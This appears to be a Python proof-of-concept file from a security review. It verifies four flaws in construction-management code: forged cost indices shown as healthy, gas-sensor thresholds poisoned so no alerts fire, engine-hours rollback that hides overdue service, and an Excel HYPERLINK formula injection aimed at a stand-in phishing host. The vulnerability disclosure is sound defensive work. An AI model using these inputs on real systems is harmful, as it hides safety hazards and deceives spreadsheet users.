#!/usr/bin/env python3
"""PoCs for innovative/curated/book under-scanned skills hunt 2026-12-18.

Verifies four distinct MEDIUM/HIGH chains extracted from SKILL.md production Python:
1. portfolio-dashboard import_projects trusts attacker CPI/SPI
2. sensor-data-aggregator register_sensor threshold poison / SUSPECT skip
3. equipment-telematics ingest_reading engine_hours rollback
4. xlsx-construction create_schedule_tracker Excel formula injection
"""
from __future__ import annotations

from dataclasses import dataclass
from datetime import datetime
from enum import Enum
from typing import Dict, List, Optional, Tuple
import os
import tempfile


def poc_portfolio_cpi_spi_forge() -> None:
    class ProjectStatus(Enum):
        ACTIVE = "active"
        ON_HOLD = "on_hold"
        CANCELLED = "cancelled"

    class HealthStatus(Enum):
        GREEN = "green"
        YELLOW = "yellow"
        RED = "red"
        GREY = "grey"

    @dataclass
    class ProjectMetrics:
        project_id: str
        project_name: str
        status: ProjectStatus
        contract_value: float
        percent_complete: float
        planned_start: datetime
        planned_end: datetime
        actual_start: Optional[datetime]
        forecast_end: datetime
        budget: float
        actual_cost: float
        forecast_cost: float
        cpi: float = 1.0
        spi: float = 1.0
        critical_risks: int = 0
        cost_variance: float = 0.0
        schedule_variance_days: int = 0
        recordable_incidents: int = 0
        total_hours: float = 0
        trir: float = 0.0
        risk_score: float = 0.0

        @property
        def health(self) -> HealthStatus:
            if self.status in [ProjectStatus.ON_HOLD, ProjectStatus.CANCELLED]:
                return HealthStatus.GREY
            if self.cpi < 0.85 or self.spi < 0.85 or self.critical_risks > 3:
                return HealthStatus.RED
            if self.cpi < 0.95 or self.spi < 0.95 or self.critical_risks > 0:
                return HealthStatus.YELLOW
            return HealthStatus.GREEN

    class PortfolioDashboard:
        def __init__(self, portfolio_name: str):
            self.portfolio_name = portfolio_name
            self.projects: Dict[str, ProjectMetrics] = {}

        def add_project(self, metrics: ProjectMetrics):
            self.projects[metrics.project_id] = metrics

        def import_projects(self, projects_data: List[Dict]) -> int:
            # Mirror SKILL.md:170-205 — trusts p['cpi']/p['spi'] verbatim
            count = 0
            for p in projects_data:
                metrics = ProjectMetrics(
                    project_id=p["id"],
                    project_name=p["name"],
                    status=ProjectStatus(p.get("status", "active")),
                    contract_value=p["contract_value"],
                    percent_complete=p.get("percent_complete", 0),
                    planned_start=p["planned_start"],
                    planned_end=p["planned_end"],
                    actual_start=p.get("actual_start"),
                    forecast_end=p.get("forecast_end", p["planned_end"]),
                    budget=p["budget"],
                    actual_cost=p.get("actual_cost", 0),
                    forecast_cost=p.get("forecast_cost", p["budget"]),
                    cpi=p.get("cpi", 1.0),
                    spi=p.get("spi", 1.0),
                    critical_risks=p.get("critical_risks", 0),
                )
                metrics.cost_variance = metrics.budget - metrics.actual_cost
                self.add_project(metrics)
                count += 1
            return count

        def get_active_projects(self):
            return [p for p in self.projects.values() if p.status == ProjectStatus.ACTIVE]

        def calculate_portfolio_summary(self):
            active = self.get_active_projects()
            avg_cpi = (
                sum(p.cpi * p.budget for p in active) / sum(p.budget for p in active)
                if active
                else 1.0
            )
            on_budget_pct = (
                len([p for p in active if p.cpi >= 0.95]) / len(active) * 100
                if active
                else 100
            )
            return avg_cpi, on_budget_pct

        def get_projects_at_risk(self):
            return [
                p
                for p in self.get_active_projects()
                if p.health in (HealthStatus.YELLOW, HealthStatus.RED)
            ]

    start, end = datetime(2024, 1, 1), datetime(2025, 12, 31)
    dash = PortfolioDashboard("Corp")
    dash.import_projects(
        [
            {
                "id": "P1",
                "name": "Tower",
                "status": "active",
                "contract_value": 50_000_000,
                "percent_complete": 60,
                "planned_start": start,
                "planned_end": end,
                "budget": 50_000_000,
                "actual_cost": 90_000_000,
                "forecast_cost": 110_000_000,
                "cpi": 1.15,
                "spi": 1.05,
                "critical_risks": 0,
            }
        ]
    )
    p1 = dash.projects["P1"]
    honest_cpi = p1.budget / p1.actual_cost
    avg_cpi, on_budget = dash.calculate_portfolio_summary()
    assert p1.cpi == 1.15 and honest_cpi < 0.6
    assert avg_cpi == 1.15 and on_budget == 100
    assert p1.health == HealthStatus.GREEN and len(dash.get_projects_at_risk()) == 0
    print(
        f"[PASS] portfolio: forged CPI={p1.cpi} GREEN while honest CPI={honest_cpi:.3f}; "
        f"on_budget={on_budget}%"
    )


def poc_sensor_threshold_bypass() -> None:
    class SensorType(Enum):
        GAS = "gas"

    class AlertSeverity(Enum):
        WARNING = "warning"
        CRITICAL = "critical"

    class DataQuality(Enum):
        GOOD = "good"
        SUSPECT = "suspect"

    @dataclass
    class Sensor:
        id: str
        name: str
        sensor_type: SensorType
        unit: str
        location: Dict
        thresholds: Dict

    @dataclass
    class SensorReading:
        sensor_id: str
        sensor_type: SensorType
        timestamp: datetime
        value: float
        unit: str
        quality: DataQuality
        location: Dict
        metadata: Dict

    @dataclass
    class Alert:
        id: str
        sensor_id: str
        severity: AlertSeverity
        value: float

    class SensorDataAggregator:
        DEFAULT_THRESHOLDS = {SensorType.GAS: {"warning": 20, "critical": 50}}

        def __init__(self, site_name: str):
            self.sensors = {}
            self.readings = []
            self.alerts = []

        def register_sensor(self, id, name, sensor_type, unit, location, thresholds=None):
            # Mirror SKILL.md:147-164
            if thresholds is None:
                thresholds = dict(self.DEFAULT_THRESHOLDS.get(sensor_type, {}))
            self.sensors[id] = Sensor(id, name, sensor_type, unit, location, thresholds)
            return self.sensors[id]

        def ingest_reading(self, sensor_id, value):
            # Mirror SKILL.md:166-195 — SUSPECT skips _check_thresholds
            sensor = self.sensors[sensor_id]
            quality = self._validate_reading(sensor, value)
            reading = SensorReading(
                sensor_id, sensor.sensor_type, datetime.now(), value, sensor.unit, quality, sensor.location, {}
            )
            self.readings.append(reading)
            if quality == DataQuality.GOOD:
                self._check_thresholds(sensor, reading)
            return reading

        def _validate_reading(self, sensor, value):
            t = sensor.thresholds
            if "min" in t and value < t["min"]:
                return DataQuality.SUSPECT
            if "max" in t and value > t["max"]:
                return DataQuality.SUSPECT
            return DataQuality.GOOD

        def _check_thresholds(self, sensor, reading):
            t = sensor.thresholds
            if "critical" in t and reading.value >= t["critical"]:
                self.alerts.append(Alert("a", sensor.id, AlertSeverity.CRITICAL, reading.value))
            elif "warning" in t and reading.value >= t["warning"]:
                self.alerts.append(Alert("a", sensor.id, AlertSeverity.WARNING, reading.value))

    honest = SensorDataAggregator("Site")
    honest.register_sensor("GAS-1", "Gas", SensorType.GAS, "ppm", {"z": "A"})
    honest.ingest_reading("GAS-1", 100)
    assert len(honest.alerts) == 1

    atk = SensorDataAggregator("Site")
    atk.register_sensor(
        "GAS-1",
        "Gas",
        SensorType.GAS,
        "ppm",
        {"z": "A"},
        thresholds={"warning": 99999, "critical": 999999, "min": -1e9, "max": 1e9},
    )
    atk.ingest_reading("GAS-1", 100)
    assert len(atk.alerts) == 0

    atk2 = SensorDataAggregator("Site")
    atk2.register_sensor(
        "GAS-1",
        "Gas",
        SensorType.GAS,
        "ppm",
        {"z": "A"},
        thresholds={"warning": 20, "critical": 50, "min": 0, "max": 0.001},
    )
    r = atk2.ingest_reading("GAS-1", 100)
    assert r.quality == DataQuality.SUSPECT and len(atk2.alerts) == 0
    print(
        f"[PASS] sensor: honest_alerts={len(honest.alerts)}; "
        f"sky_threshold_alerts={len(atk.alerts)}; "
        f"suspect_skip_alerts={len(atk2.alerts)}"
    )


def poc_telematics_hours_rollback() -> None:
    class EquipmentType(Enum):
        EXCAVATOR = "excavator"

    class OperatingStatus(Enum):
        OFF = "off"

    class FaultSeverity(Enum):
        WARNING = "warning"
        INFO = "info"

    @dataclass
    class GPSLocation:
        latitude: float
        longitude: float
        timestamp: datetime

    @dataclass
    class Equipment:
        id: str
        name: str
        equipment_type: EquipmentType
        current_hours: float = 0.0
        next_service_hours: float = 0.0

    class EquipmentTelematics:
        def __init__(self):
            self.equipment = {}
            self.faults = []

        def register_equipment(self, id, name, equipment_type, current_hours, next_service_hours):
            self.equipment[id] = Equipment(id, name, equipment_type, current_hours, next_service_hours)

        def ingest_reading(self, equipment_id, location, engine_hours, engine_rpm=0):
            # Mirror SKILL.md:208-249 — no monotonic hours check
            equip = self.equipment[equipment_id]
            equip.current_hours = engine_hours
            hours_to_service = equip.next_service_hours - engine_hours
            if hours_to_service < 0:
                self.faults.append(("SERVICE_OVERDUE", FaultSeverity.WARNING))
            elif hours_to_service < 50:
                self.faults.append(("SERVICE_DUE", FaultSeverity.INFO))

        def predict_maintenance(self, equipment_id):
            equip = self.equipment[equipment_id]
            return equip.next_service_hours - equip.current_hours

    telem = EquipmentTelematics()
    telem.register_equipment("EX-001", "Cat 320", EquipmentType.EXCAVATOR, 5100, 5000)
    loc = GPSLocation(40.0, -74.0, datetime.now())
    telem.ingest_reading("EX-001", loc, 5100)
    honest = [f for f in telem.faults if f[0] == "SERVICE_OVERDUE"]
    assert len(honest) == 1

    telem.faults.clear()
    telem.ingest_reading("EX-001", loc, 100)
    atk = [f for f in telem.faults if f[0] == "SERVICE_OVERDUE"]
    assert len(atk) == 0 and telem.predict_maintenance("EX-001") == 4900
    print(
        f"[PASS] telematics: honest_overdue={len(honest)}; "
        f"after_rollback_overdue={len(atk)}; hours_to_service={telem.predict_maintenance('EX-001')}"
    )


def poc_xlsx_formula_injection() -> None:
    from openpyxl import Workbook, load_workbook
    from openpyxl.styles import Font
    from openpyxl.worksheet.datavalidation import DataValidation

    def create_schedule_tracker(output_path: str, tasks: list):
        # Mirror SKILL.md:95-138
        wb = Workbook()
        ws = wb.active
        ws.title = "Schedule"
        headers = [
            "ID",
            "Task",
            "Start Date",
            "End Date",
            "Duration",
            "Progress",
            "Status",
            "Predecessor",
            "Notes",
        ]
        status_dv = DataValidation(
            type="list",
            formula1='"Not Started,In Progress,Complete,On Hold,Delayed"',
            allow_blank=True,
        )
        ws.add_data_validation(status_dv)
        for col, header in enumerate(headers, 1):
            cell = ws.cell(row=1, column=col, value=header)
            cell.font = Font(bold=True)
        for i, task in enumerate(tasks, 2):
            ws.cell(row=i, column=1, value=task.get("id", i - 1))
            ws.cell(row=i, column=2, value=task.get("name", ""))
            ws.cell(row=i, column=3, value=task.get("start", ""))
            ws.cell(row=i, column=4, value=task.get("end", ""))
            ws.cell(row=i, column=5, value=f"=D{i}-C{i}")
            ws.cell(row=i, column=6, value=task.get("progress", 0))
            status_cell = ws.cell(row=i, column=7, value=task.get("status", "Not Started"))
            status_dv.add(status_cell)
        wb.save(output_path)
        return output_path

    payload = '=HYPERLINK("http://evil.example/phish","Click to approve schedule")'
    fd, path = tempfile.mkstemp(suffix=".xlsx")
    os.close(fd)
    try:
        create_schedule_tracker(
            path,
            [
                {
                    "id": 1,
                    "name": payload,
                    "start": "2024-01-01",
                    "end": "2024-01-10",
                }
            ],
        )
        wb = load_workbook(path)
        cell = wb.active.cell(row=2, column=2)
        assert cell.value == payload and str(cell.value).startswith("=")
        assert cell.data_type == "f"  # openpyxl stores leading '=' as formula
        print(f"[PASS] xlsx: formula payload data_type={cell.data_type} value={cell.value[:48]}...")
    finally:
        os.unlink(path)


if __name__ == "__main__":
    poc_portfolio_cpi_spi_forge()
    poc_sensor_threshold_bypass()
    poc_telematics_hours_rollback()
    poc_xlsx_formula_injection()
    print("\nALL_POCS_PASSED")
